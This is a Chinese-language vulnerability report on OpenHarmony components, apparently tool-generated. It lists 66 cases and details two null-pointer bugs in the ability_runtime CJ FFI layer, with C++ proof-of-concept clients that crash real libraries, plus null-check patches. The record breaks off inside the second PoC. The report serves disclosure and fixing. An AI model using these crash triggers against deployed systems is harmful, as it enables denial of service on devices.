# OpenHarmony 漏洞分析报告

生成日期：2026-12-22
工具版本：WildTrace (master)
分析范围：66 个案例（公开 CVE 缺口回验 21 条 + 新发现 45 条）；修复补丁 65/66；案例证据层级：真库 22、重建库 13、等价 17、源级 14

## 分析对象与版本窗口

本报告的分析对象是 OpenHarmony 主干代码的逐组件检出，而非某一个全量提交：各组件的检出/校验提交不同（随检出时点而变），逐案记录在 `cases/<case>/case.json` 的 `expected_commit` 与 `branch_evidence` 字段。当前 66 个案例按组件统计如下：

| 组件 | 案例数 | 其中可执行 PoC |
|---|---|---|
| applications/standard/calendardata | 1 | 1 |
| applications/standard/photos | 1 | 1 |
| base/account/os_account | 1 | 1 |
| base/global/i18n | 1 | 1 |
| base/hiviewdfx/hiappevent | 2 | 2 |
| base/notification/common_event_service | 1 | 1 |
| base/security/asset | 1 | 1 |
| base/tee/tee_os_kernel | 1 | 1 |
| base/web/webview | 1 | 1 |
| drivers/hdf_core | 1 | 1 |
| drivers/peripheral/camera | 1 | 1 |
| drivers/peripheral/usb | 2 | 2 |
| foundation/ability/ability_runtime | 4 | 4 |
| foundation/bundlemanager/bundle_framework | 5 | 4 |
| foundation/communication/bluetooth_service | 1 | 1 |
| foundation/communication/dsoftbus | 1 | 1 |
| foundation/communication/ipc/interfaces/innerkits/cj | 2 | 2 |
| foundation/communication/netmanager_ext | 1 | 0 |
| foundation/distributeddatamgr/kv_store | 1 | 1 |
| foundation/distributeddatamgr/relational_store | 1 | 1 |
| foundation/distributeddatamgr/udmf | 4 | 4 |
| foundation/graphic/graphic_2d | 2 | 2 |
| foundation/multimedia/av_session | 1 | 1 |
| foundation/multimedia/image_framework | 7 | 7 |
| foundation/systemabilitymgr/samgr_lite | 1 | 1 |
| third_party/cJSON | 1 | 1 |
| third_party/curl | 2 | 0 |
| third_party/ffmpeg | 16 | 6 |
| third_party/lwip | 1 | 1 |
| third_party/openssl | 1 | 1 |
| **合计** | **66** | **52** |

> 「可执行 PoC」指在真实库、重建库或等价环境取得运行级证据的案例；其余为源码级证据，原因见各案正文。

## 案例总览

| # | 案例 | CVE | CWE | 组件 | 发现方式 | 严重程度 | PoC / 运行证据 |
|---|---|---|---|---|---|---|---|
| 1 | ability_cj_context_null_errptr | 新发现 | CWE-476 | foundation/ability/ability_runtime | 新发现 | Medium (5.5) | ✅ 真库 |
| 2 | ability_cj_getwantinfo_null_handle | 新发现 | CWE-476 | foundation/ability/ability_runtime | 新发现 | Medium (5.5) | ✅ 真库 |
| 3 | ability_cj_want_null_element | 新发现 | CWE-476 | foundation/ability/ability_runtime | 新发现 | Medium (5.5) | ✅ 真库 |
| 4 | asset_group_ids_overflow | 新发现 | CWE-787 | base/security/asset | 新发现 | High (7.1) | ✅ 等价 |
| 5 | audio_usb_mixer_buildunitctl_null_deref | 新发现 | CWE-476 | drivers/hdf_core | 新发现 | Medium (5.5) | ✅ 等价 |
| 6 | avsession_cj_array_negsize | 新发现 | CWE-1284 | foundation/multimedia/av_session | 新发现 | Medium (5.5) | ✅ 等价 |
| 7 | bt_service_dereg_server_observer_null_deref | 新发现 | CWE-476 | foundation/communication/bluetooth_service | 新发现 | High (5.5) | ✅ 真库 |
| 8 | bundle_cj_ffi_null_cstr | 新发现 | CWE-476 | foundation/bundlemanager/bundle_framework | 新发现 | Medium (5.5) | ✅ 真库 |
| 9 | bundle_cj_zip_null_errptr | 新发现 | CWE-476 | foundation/bundlemanager/bundle_framework | 新发现 | Medium (5.5) | ✅ 真库 |
| 10 | bundle_ndk_resourceinfo_int_overflow | 新发现 | CWE-190 | foundation/bundlemanager/bundle_framework | 新发现 | Medium (5.5) | ✅ 重建库 |
| 11 | bundle_router_map_deep_copy_stack_overflow | 新发现 | CWE-674 | foundation/bundlemanager/bundle_framework | 新发现 | Medium (5.5) | ✅ 等价 |
| 12 | calendar_cj_eventfree_invalid_free | 新发现 | CWE-416 | applications/standard/calendardata | 新发现 | Medium (5.1) | ✅ 等价 |
| 13 | camera_requestbuffer_null_deref | 新发现 | CWE-476 | drivers/peripheral/camera | 新发现 | Medium (5.5) | ✅ 等价 |
| 14 | cjson_merge_alias | CVE-2026-87933 | CWE-416 | third_party/cJSON | 缺口回验 | High (8.1) | ✅ 重建库 |
| 15 | color_cj_null_errptr | 新发现 | CWE-476 | foundation/graphic/graphic_2d | 新发现 | Medium (5.5) | ✅ 真库 |
| 16 | comevent_cj_setdataparameters_null_head | 新发现 | CWE-476 | base/notification/common_event_service | 新发现 | Medium (5.5) | ✅ 重建库 |
| 17 | curl_native_ca_reuse | CVE-2026-80231 | CWE-488 | third_party/curl | 缺口回验 | Medium (4.8) | 源级 |
| 18 | curl_psl_supercookie | CVE-2026-82209 | CWE-201 | third_party/curl | 缺口回验 | Low (3.7) | 源级 |
| 19 | dsoftbus_compress_flag_prefix_cmp | 新发现 | CWE-697 | foundation/communication/dsoftbus | 新发现 | Low (3.5) | ✅ 等价 |
| 20 | egl_mesa_null_hook | 新发现 | CWE-476 | foundation/graphic/graphic_2d | 新发现 | Medium (4.7) | ✅ 等价 |
| 21 | ffmpeg_cfhd_transform2_width_oob | CVE-2026-70632 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级 |
| 22 | ffmpeg_convolution_setup_oob | CVE-2026-90815 | CWE-125 | third_party/ffmpeg | 缺口回验 | Low (5.3) | 源级 |
| 23 | ffmpeg_dvbsub_parser_capacity_overflow | CVE-2026-70628 | CWE-190 (leading to CWE-787) | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级 |
| 24 | ffmpeg_exr_dwa_dim8_oob_write | CVE-2025-59732 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.0) | ✅ 重建库 |
| 25 | ffmpeg_exr_dwa_mixed_pixel_type | CVE-2025-59733 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.0) | ✅ 重建库 |
| 26 | ffmpeg_exr_dwa_rle_raw_oob | CVE-2025-59731 | CWE-125 | third_party/ffmpeg | 缺口回验 | Medium (6.9) | ✅ 重建库 |
| 27 | ffmpeg_floodfill_point_stack_oob | CVE-2026-65705 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级 |
| 28 | ffmpeg_hqdn3d_dynamic_size_oob | CVE-2026-66036 | CWE-122 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级 |
| 29 | ffmpeg_iamf_count_label_dos | CVE-2026-66037 | CWE-400 (unbounded allocation DoS) | third_party/ffmpeg | 缺口回验 | Medium (6.5) | ✅ 重建库 |
| 30 | ffmpeg_lcldec_zlib_tail_disclosure | CVE-2026-66038 | CWE-908 | third_party/ffmpeg | 缺口回验 | Medium (6.5) | 源级 |
| 31 | ffmpeg_nvdec_sep_ref_doublefree | CVE-2026-64832 | CWE-415 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级 |
| 32 | ffmpeg_quirc_resize_oob | CVE-2026-66041 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级 |
| 33 | ffmpeg_rscc_short_deflate_uninit_leak | CVE-2026-70629 | CWE-908 | third_party/ffmpeg | 缺口回验 | Medium (6.5) | ✅ 重建库 |
| 34 | ffmpeg_swaprect_temp_row_oob | CVE-2026-65706 | CWE-787 | third_party/ffmpeg | 缺口回验 | High (8.8) | 源级 |
| 35 | ffmpeg_ty_ac3_trim_underflow | CVE-2026-65704 | CWE-191 (underflow leading to CWE-787) | third_party/ffmpeg | 缺口回验 | High (8.8) | ✅ 重建库 |
| 36 | ffmpeg_wmaenc_extradata_padding | CVE-2026-52296 | CWE-125 | third_party/ffmpeg | 缺口回验 | Medium (6.5) | 源级 |
| 37 | hiappevent_cj_params_null_head | 新发现 | CWE-476 | base/hiviewdfx/hiappevent | 新发现 | Medium (5.5) | ✅ 重建库 |
| 38 | hiappevent_ffi_watcher_null_filter | 新发现 | CWE-476 | base/hiviewdfx/hiappevent | 新发现 | Medium (5.5) | ✅ 真库 |
| 39 | i18n_cj_ffi_null_cstr | 新发现 | CWE-476 | base/global/i18n | 新发现 | Medium (5.5) | ✅ 重建库 |
| 40 | image_cj_null_errptr | 新发现 | CWE-476 | foundation/multimedia/image_framework | 新发现 | Medium (5.5) | ✅ 真库 |
| 41 | image_cj_props_null_head | 新发现 | CWE-476 | foundation/multimedia/image_framework | 新发现 | Medium (5.5) | ✅ 真库 |
| 42 | image_convert_dest_size_mismatch_p010 | 新发现 | CWE-787 | foundation/multimedia/image_framework | 新发现 | Medium (5.3) | ✅ 真库 |
| 43 | image_framework_p010_budget_wrap | 新发现 | CWE-190 | foundation/multimedia/image_framework | 新发现 | Medium (5.3) | ✅ 真库 |
| 44 | image_p010_swap_bufsize_oob | 新发现 | CWE-125 | foundation/multimedia/image_framework | 新发现 | Medium (6.1) | ✅ 真库 |
| 45 | image_rgba1010102_budget_wrap | 新发现 | CWE-190 | foundation/multimedia/image_framework | 新发现 | Medium (5.3) | ✅ 真库 |
| 46 | image_stride_oob_read | 新发现 | CWE-125 | foundation/multimedia/image_framework | 新发现 | Medium (6.1) | ✅ 真库 |
| 47 | insight_intent_query_type_null_deref | 新发现 | CWE-476 | foundation/ability/ability_runtime | 新发现 | Medium (4.4) | ✅ 等价 |
| 48 | installd_copydir_dest_symlink | 新发现 | CWE-59 | foundation/bundlemanager/bundle_framework | 新发现 | High (7.0) | 源级 |
| 49 | ipc_cj_array_null_validation | 新发现 | CWE-476 | foundation/communication/ipc/interfaces/innerkits/cj | 新发现 | Medium (5.5) | ✅ 真库 |
| 50 | ipc_cj_write_array_len_overflow | 新发现 | CWE-190 | foundation/communication/ipc/interfaces/innerkits/cj | 新发现 | Medium (5.5) | ✅ 真库 |
| 51 | kv_ffi_array_validation | 新发现 | CWE-476 | foundation/distributeddatamgr/kv_store | 新发现 | Medium (5.5) | ✅ 等价 |
| 52 | lwip_snmp_auth_param_stack_overflow | CVE-2026-8836 | CWE-121 | third_party/lwip | 缺口回验 | Critical (9.8) | ✅ 等价 |
| 53 | netmanager_ext_networkslice_missing_authz | 新发现 | CWE-862 | foundation/communication/netmanager_ext | 新发现 | Medium (6.6) | 源级 |
| 54 | openssl_ocb_oneshot_iv_discard | CVE-2026-45445 | CWE-325 | third_party/openssl | 缺口回验 | High (7.4) | ✅ 真库 |
| 55 | osaccount_cj_setdataparameters_null_head | 新发现 | CWE-476 | base/account/os_account | 新发现 | Medium (5.5) | ✅ 重建库 |
| 56 | photos_imageeditor_format_string | 新发现 | CWE-134 | applications/standard/photos | 新发现 | Medium (4.4) | ✅ 等价 |
| 57 | rdb_cj_blob_null_head | 新发现 | CWE-476 | foundation/distributeddatamgr/relational_store | 新发现 | Medium (5.5) | ✅ 等价 |
| 58 | samgr_lite_syscap_uaf | 新发现 | CWE-416 | foundation/systemabilitymgr/samgr_lite | 新发现 | Medium (5.1) | ✅ 等价 |
| 59 | tee_os_kernel_procmgr_unlock_after_free | 新发现 | CWE-416 | base/tee/tee_os_kernel | 新发现 | High (7.1) | ✅ 等价 |
| 60 | udmf_cj_free_null | 新发现 | CWE-476 | foundation/distributeddatamgr/udmf | 新发现 | Medium (5.5) | ✅ 真库 |
| 61 | udmf_ffi_setproperties_null_tag | 新发现 | CWE-476 | foundation/distributeddatamgr/udmf | 新发现 | Medium (5.5) | ✅ 真库 |
| 62 | udmf_record_details_null_head | 新发现 | CWE-476 | foundation/distributeddatamgr/udmf | 新发现 | Medium (5.5) | ✅ 真库 |
| 63 | udmf_record_null_type | 新发现 | CWE-476 | foundation/distributeddatamgr/udmf | 新发现 | Medium (5.5) | ✅ 真库 |
| 64 | usb_ddk_permission_dangling_fnptr | 新发现 | CWE-672 | drivers/peripheral/usb | 新发现 | Medium (5.3) | ✅ 等价 |
| 65 | usbfn_cfgmgr_registerprop_null_deref | 新发现 | CWE-476 | drivers/peripheral/usb | 新发现 | Medium (5.5) | ✅ 等价 |
| 66 | webview_cj_ffi_null_cstr | 新发现 | CWE-476 | base/web/webview | 新发现 | Medium (5.5) | ✅ 重建库 |

## ability-cj-context-null-errptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/ability/ability_runtime |
| 源码文件 | foundation/ability/ability_runtime/frameworks/cj/ffi/cj_application_context_ffi.cpp:162-171（FfiCJApplicationContextSetColorMode：L167 `*errCode = ...` 无判空） |
| 关键行号 | [162, 171] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/ability/ability_runtime/frameworks/cj/ffi/cj_application_context_ffi.cpp:162-171（FfiCJApplicationContextSetColorMode：L167 `*errCode = ...` 无判空）` 关键行号 [162, 171]，摘自案例目录 `source_snippet.txt`）：

```c
    auto languageString = std::string(language);
    context->OnSetLanguage(languageString);
}

void FfiCJApplicationContextSetColorMode(int64_t id, int32_t colorMode, int32_t *errCode)
{
    auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
    if (context == nullptr) {
        TAG_LOGE(AAFwkTag::CONTEXT, "null context");
        *errCode = ERR_ABILITY_RUNTIME_EXTERNAL_INVALID_PARAMETER;
        return;
    }
    context->OnSetColorMode(colorMode);
}

CjAppProcessState ConvertToJsAppProcessState(const AppExecFwk::AppProcessState &appProcessState, const bool &isFocused)
{
    CjAppProcessState processState;

```

### 2. 漏洞详细描述

cj_application_context_ffi.cpp 的 14 个 FfiCJApplicationContext* 导出函数（OnOnEnvironment/OnOnEnvironmentV2/OnOnAbilityLifecycle/OnOnApplicationStateChange/OnOff/SetFont/SetLanguage/SetColorMode/GetRunningProcessInformation/KillAllProcesses/GetCurrentAppCloneIndex/RestartApp/ClearUpApplicationData/SetSupportedProcessCache）均通过 `FFI::FFIData::GetData<CJApplicationContext>(id)` 取句柄；context 为空（未知或已释放 id）时直接写 `*errCode = ERR_ABILITY_RUNTIME_EXTERNAL_INVALID_PARAMETER;`（401），入口未判 errCode 为空。传 errCode=NULL 即在错误处理路径写空地址。v5.1/v6.0 为 13 个函数/15 处写点，v7.0/master 为 14 个函数/16 处写点；master 4ae23f04 仍无判空修复。

**触发条件**：调用 FfiCJApplicationContextSetColorMode(-1, 0, nullptr)。对照：id=-1、errCode=&err 时函数正常返回并写入 err=401；FfiCJApplicationContextClearUpApplicationData(-1, &err) 同样返回 err=401，control_exit=0。

**影响路径**：FfiCJApplicationContextSetColorMode（L162-171，L167 写 *errCode）；同文件另有 13 个带 int32_t *errCode 的导出入口（共 14 个，16 处写点）

### 3. PoC 源代码

```c
/* Real-library client for ability_runtime CJ ApplicationContext FFI null errCode deref.
 *
 * Target: real libcj_ability_ffi.z.so
 *   FfiCJApplicationContextSetColorMode(int64_t id, int32_t colorMode, int32_t *errCode)
 *   FfiCJApplicationContextClearUpApplicationData(int64_t id, int32_t *errCode)
 *   FfiCJApplicationContextOnOnEnvironment(int64_t id, ..., int32_t *errCode)
 *
 * All ApplicationContext FFI wrappers resolve the context via
 * FFI::FFIData::GetData<CJApplicationContext>(id) and, when the handle is
 * unknown (context == nullptr), immediately execute
 *     *errCode = ERR_ABILITY_RUNTIME_EXTERNAL_INVALID_PARAMETER;
 * without checking errCode for null.  Passing id = -1 and errCode = nullptr
 * writes to address 0 -> SIGSEGV.
 *
 *   ./client <lib> control  -> unknown id, valid &err, returns normally with err set
 *   ./client <lib> trigger  -> unknown id, errCode=nullptr
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

using SetColorModeFn = void (*)(int64_t, int32_t, int32_t *);
using ClearDataFn = void (*)(int64_t, int32_t *);

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto setColorMode = reinterpret_cast<SetColorModeFn>(
        dlsym(h, "FfiCJApplicationContextSetColorMode"));
    auto clearData = reinterpret_cast<ClearDataFn>(
        dlsym(h, "FfiCJApplicationContextClearUpApplicationData"));
    if (setColorMode == nullptr || clearData == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }
    int32_t err = -12345;
    int32_t *errPtr = control ? &err : nullptr;
    fprintf(stderr, "[run] %s FfiCJApplicationContextSetColorMode(id=-1, colorMode=0, errCode=%p)\n",
        control ? "control" : "trigger", static_cast<void *>(errPtr));
    fflush(stderr);
    setColorMode(-1, 0, errPtr);
    fprintf(stderr, "[run] returned err=%d\n", err);
    fflush(stderr);
    if (control) {
        err = -12345;
        fprintf(stderr, "[run] control FfiCJApplicationContextClearUpApplicationData(id=-1, errCode=%p)\n",
            static_cast<void *>(&err));
        fflush(stderr);
        clearData(-1, &err);
        fprintf(stderr, "[run] returned err=%d\n", err);
        fflush(stderr);
    }
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/ability_cj_context_null_errptr/run.sh      # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/ability_cj_context_null_errptr/run_gdb.sh  # gdb：libcj_ability_ffi 0x264c1 = cj_application_context_ffi.cpp:167']

### 4. 影响分析

**影响的代码模块**：foundation/ability/ability_runtime

**影响的功能模块**：foundation/ability/ability_runtime · frameworks/cj/ffi

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 4ae23f04b8f4 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 14 个带 `int32_t *errCode` 的 FfiCJApplicationContext* 入口首行增加 `if (errCode == nullptr) { TAG_LOGE(AAFwkTag::CONTEXT, "null errCode"); return <-1 / {} / 空>; }`，再执行 GetData 与错误分支；补丁见 cases/ability_cj_context_null_errptr/patch.diff（镜像 patches/ability_cj_context_null_errptr.patch，覆盖 14 个函数）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/ability/ability_runtime/frameworks/cj/ffi/cj_application_context_ffi.cpp
+++ b/foundation/ability/ability_runtime/frameworks/cj/ffi/cj_application_context_ffi.cpp
@@ -63,6 +63,10 @@
 int32_t FfiCJApplicationContextOnOnEnvironment(int64_t id, void (*cfgCallback)(CConfiguration),
                                                void (*memCallback)(int32_t), int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return -1;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -75,6 +79,10 @@
 int32_t FfiCJApplicationContextOnOnEnvironmentV2(int64_t id, void (*cfgCallback)(CConfigurationV2),
                                                  void (*memCallback)(int32_t), int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return -1;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -86,6 +94,10 @@
 
 int32_t FfiCJApplicationContextOnOnAbilityLifecycle(int64_t id, CArrI64 cFuncIds, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return -1;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -103,6 +115,10 @@
 int32_t FfiCJApplicationContextOnOnApplicationStateChange(int64_t id, void (*foregroundCallback)(void),
                                                           void (*backgroundCallback)(void), int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return -1;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -114,6 +130,10 @@
 
 void FfiCJApplicationContextOnOff(int64_t id, const char *type, int32_t callbackId, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -137,6 +157,10 @@
 
 void FfiCJApplicationContextSetFont(int64_t id, const char *font, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -149,6 +173,10 @@
 
 void FfiCJApplicationContextSetLanguage(int64_t id, const char *language, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -161,6 +189,10 @@
 
 void FfiCJApplicationContextSetColorMode(int64_t id, int32_t colorMode, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -198,6 +230,10 @@
 
 CArrProcessInformation FfiCJApplicationContextGetRunningProcessInformation(int64_t id, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return {};
+    }
     CArrProcessInformation cArrProcessInformation = {.head = nullptr, .size = 0};
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
@@ -231,6 +267,10 @@
 
 void FfiCJApplicationContextKillAllProcesses(int64_t id, bool clearPageStack, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -242,6 +282,10 @@
 
 int32_t FfiCJApplicationContextGetCurrentAppCloneIndex(int64_t id, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return -1;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -253,6 +297,10 @@
 
 void FfiCJApplicationContextRestartApp(int64_t id, WantHandle want, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -270,6 +318,10 @@
 
 void FfiCJApplicationContextClearUpApplicationData(int64_t id, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");
@@ -281,6 +333,10 @@
 
 void FfiCJApplicationContextSetSupportedProcessCache(int64_t id, bool isSupported, int32_t *errCode)
 {
+    if (errCode == nullptr) {
+        TAG_LOGE(AAFwkTag::CONTEXT, "null errCode");
+        return;
+    }
     auto context = FFI::FFIData::GetData<CJApplicationContext>(id);
     if (context == nullptr) {
         TAG_LOGE(AAFwkTag::CONTEXT, "null context");

```

---

## ability-cj-getwantinfo-null-handle

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/ability/ability_runtime |
| 源码文件 | foundation/ability/ability_runtime/frameworks/cj/ffi/cj_want_ffi.cpp:187-212（FFICJWantGetWantInfo：L196 actualWant->GetElement() 无判空） |
| 关键行号 | [187, 277] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/ability/ability_runtime/frameworks/cj/ffi/cj_want_ffi.cpp:187-212（FFICJWantGetWantInfo：L196 actualWant->GetElement() 无判空）` 关键行号 [187, 277]，摘自案例目录 `source_snippet.txt`）：

```c
    delete actualWant;
    actualWant = nullptr;
}

CJWantParams* FFICJWantGetWantInfo(WantHandle want)
{
    CJWantParams* buffer = static_cast<CJWantParams*>(malloc(sizeof(CJWantParams)));
    if (buffer == nullptr) {
        TAG_LOGE(AAFwkTag::DEFAULT, "null buffer");
        return nullptr;
    }

    auto actualWant = reinterpret_cast<Want*>(want);
    auto element = actualWant->GetElement();
    ElementNameHandle elementName = new ElementName(
        element.GetDeviceID(), element.GetBundleName(), element.GetAbilityName(), element.GetModuleName());
    if (elementName == nullptr) {
        free(buffer);
        TAG_LOGE(AAFwkTag::DEFAULT, "element name null");
        return nullptr;
    }
    buffer->elementName = elementName;
    buffer->flags = actualWant->GetFlags();
    buffer->uri = CreateCStringFromString(actualWant->GetUriString());
    buffer->action = CreateCStringFromString(actualWant->GetAction());
    buffer->wantType = CreateCStringFromString(actualWant->GetType());
    buffer->entities = const_cast<std::vector<std::string>*>(&(actualWant->GetEntities())); // reference vector<String>
    buffer->parameters = CreateCStringFromString(OHOS::AAFwk::WantParamWrapper(actualWant->GetParams()).ToString());
    return buffer;
}

void FFICJWantParamsDelete(CJWantParams* params)
{
    if (params == nullptr) {

```

### 2. 漏洞详细描述

FFICJWantGetWantInfo 先 malloc(buffer) 后执行 `auto actualWant = reinterpret_cast<Want*>(want);`（L195）、`auto element = actualWant->GetElement();`（L196），未检查 want 为 NULL；FFICJWantGetWantInfoV2（L251-277，L260 同行 GetElement）同缺。对照同文件 FFICJWantDelete（L178）、FFICJWantAddEntity（L234）、FFICJWantParseUri（L244）均先判空，说明该 FFI 层约定允许空句柄，Getter 属漏检。上游 master（9e413b4d）仍无修复。

**触发条件**：调用 FFICJWantGetWantInfo(nullptr)。对照：用 FFICJElementNameCreateWithContent("","com.example.test","MainAbility","") 与 FFICJWantCreateWithWantInfo 创建有效 Want，GetWantInfo/GetWantInfoV2 正常返回 uri="ohos://demo" action="act.demo"。

**影响路径**：FFICJWantGetWantInfo（L187）/ FFICJWantGetWantInfoV2（L251）（CJ_EXPORT，libcj_ability_ffi.z.so 导出）

### 3. PoC 源代码

```c
/* Real-library client for ability_runtime CJ Want FFI null handle deref.
 *
 * Target: real out/x86_64_virt/ability/ability_runtime/libcj_ability_ffi.z.so
 * Functions:
 *   FFICJWantGetWantInfo(WantHandle want)  -> CJWantParams*
 *   FFICJWantGetWantInfoV2(WantHandle want)-> CJWantParamsV2*
 *
 * Neither getter checks `want` before casting it to AAFwk::Want* and calling
 * actualWant->GetElement().  A null WantHandle dereferences null inside the
 * library (unlike FFICJWantDelete / FFICJWantAddEntity, which guard null).
 *
 *   ./client <lib> control  -> create a real Want, get its info, print fields
 *   ./client <lib> trigger  -> FFICJWantGetWantInfo(nullptr)
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct CJWantParams {
    void *elementName;
    uint32_t flags;
    char *uri;
    char *action;
    void *entities;
    char *wantType;
    char *parameters;
};

struct CJWantParamsV2 {
    void *elementName;
    uint32_t flags;
    char *uri;
    char *action;
    void *entities;
    char *wantType;
    char *parameters;
    void *fdsHead;
    int64_t fdsSize;
};

using CreateElementFn = void *(*)(char *, char *, char *, char *);
using CreateWantFn = void *(*)(CJWantParams);
using GetInfoFn = CJWantParams *(*)(void *);
using GetInfoV2Fn = CJWantParamsV2 *(*)(void *);
using DeleteWantFn = void (*)(void *);
using DeleteParamsFn = void (*)(CJWantParams *);
using DeleteParamsV2Fn = void (*)(CJWantParamsV2 *);

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto createElement = reinterpret_cast<CreateElementFn>(dlsym(h, "FFICJElementNameCreateWithContent"));
    auto createWant = reinterpret_cast<CreateWantFn>(dlsym(h, "FFICJWantCreateWithWantInfo"));
    auto getInfo = reinterpret_cast<GetInfoFn>(dlsym(h, "FFICJWantGetWantInfo"));
    auto getInfoV2 = reinterpret_cast<GetInfoV2Fn>(dlsym(h, "FFICJWantGetWantInfoV2"));
    auto deleteWant = reinterpret_cast<DeleteWantFn>(dlsym(h, "FFICJWantDelete"));
